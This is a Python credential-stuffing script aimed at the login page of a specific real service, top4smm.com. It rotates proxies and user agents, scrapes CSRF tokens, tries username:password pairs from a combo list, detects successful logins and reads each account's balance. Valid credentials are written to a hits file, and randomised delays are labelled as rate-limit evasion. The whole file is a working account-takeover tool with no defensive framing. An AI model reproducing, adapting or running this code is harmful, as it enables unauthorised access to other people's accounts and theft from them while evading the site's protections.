import requests
import re
import random
import time
from itertools import cycle

# Proxies list (load from file)
proxies = [
    {'http': 'http://user:pass@ip:port', 'https': 'http://user:pass@ip:port'},
    # Add more
]
proxy_pool = cycle(proxies)

uas = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    # Add more
]

def random_ua():
    return random.choice(uas)

def stuff_creds(username, password, proxy_list):
    session = requests.Session()
    proxy = next(proxy_pool)
    session.proxies.update(proxy)
    
    # Step 1: Get tokens
    headers = {
        'User-Agent': random_ua(),
        'Pragma': 'no-cache',
        'Accept': '*/*'
    }
    resp = session.get('https://top4smm.com/order/login', headers=headers, allow_redirects=False)
    
    key_match = re.search(r'\[_Token\]\[key\]" value="([^"]+)', resp.text)
    fields_match = re.search(r'\[fields\]" value="([^"]+)', resp.text)
    if not key_match or not fields_match:
        return {'status': 'fail', 'reason': 'No tokens'}
    
    key = key_match.group(1)
    fields = fields_match.group(1)
    
    # Step 2: Login
    data = {
        '_method': 'POST',
        f'data[_Token][key]': key,
        f'data[User][username]': username,
        f'data[User][password]': password,
        f'data[_Token][fields]': fields,
        f'data[_Token][unlocked]': 'User.password|User.username|login_one_time|one_time_code'
    }
    
    resp = session.post(
        'https://top4smm.com/order/users/login',
        data=data,
        headers=headers,
        allow_redirects=False
    )
    
    if 'href="/order/users/logout"' in resp.text:
        balance_match = re.search(r'id="top_menu_balance"[^<]*</span>([^<]+)', resp.text)
        balance = balance_match.group(1).strip() if balance_match else 'N/A'
        return {
            'status': 'hit',
            'type': 'Valid Login',
            'balance': balance,
            'proxy': proxy['http']
        }
    elif 'Invalid login or password' in resp.text:
        return {'status': 'fail', 'reason': 'Invalid creds'}
    else:
        return {'status': 'retry', 'reason': 'Unknown response'}

# Usage: Load combos.txt (user:pass per line)
with open('combos.txt', 'r') as f:
    for line in f:
        user, pwd = line.strip().split(':')
        result = stuff_creds(user, pwd, proxies)
        print(result)
        if result['status'] == 'hit':
            with open('hits.txt', 'a') as hf:
                hf.write(f"[{result['type']}][{result['proxy']}] {user}:{pwd} - Balance: {result['balance']}\n")
        time.sleep(random.uniform(2, 5))  # Rate limit evasion
